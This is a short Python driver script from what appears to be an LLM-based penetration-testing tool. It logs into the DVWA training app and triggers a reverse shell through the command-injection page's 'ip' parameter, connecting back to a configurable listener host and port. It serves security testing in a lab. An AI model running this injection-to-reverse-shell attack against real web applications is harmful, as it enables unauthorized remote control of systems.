# GambitPT — LLM-based Web Application Penetration Testing
# Copyright (c) 2026 Nestor Vasileiou. All rights reserved. See LICENSE.
# Non-commercial use with visible attribution; commercial use requires permission.
import sys

from run import login_dvwa, BASE_URL
from exploit.reverse import reverse_shell

LHOST = sys.argv[1] if len(sys.argv) > 1 else "172.17.0.1"
LPORT = sys.argv[2] if len(sys.argv) > 2 else "4444"

login_dvwa(BASE_URL)
reverse_shell(
    url=f"{BASE_URL}/vulnerabilities/exec/",
    parameter="ip",
    lhost=LHOST,
    lport=LPORT,
    extra_fields={"Submit": "Submit"},
)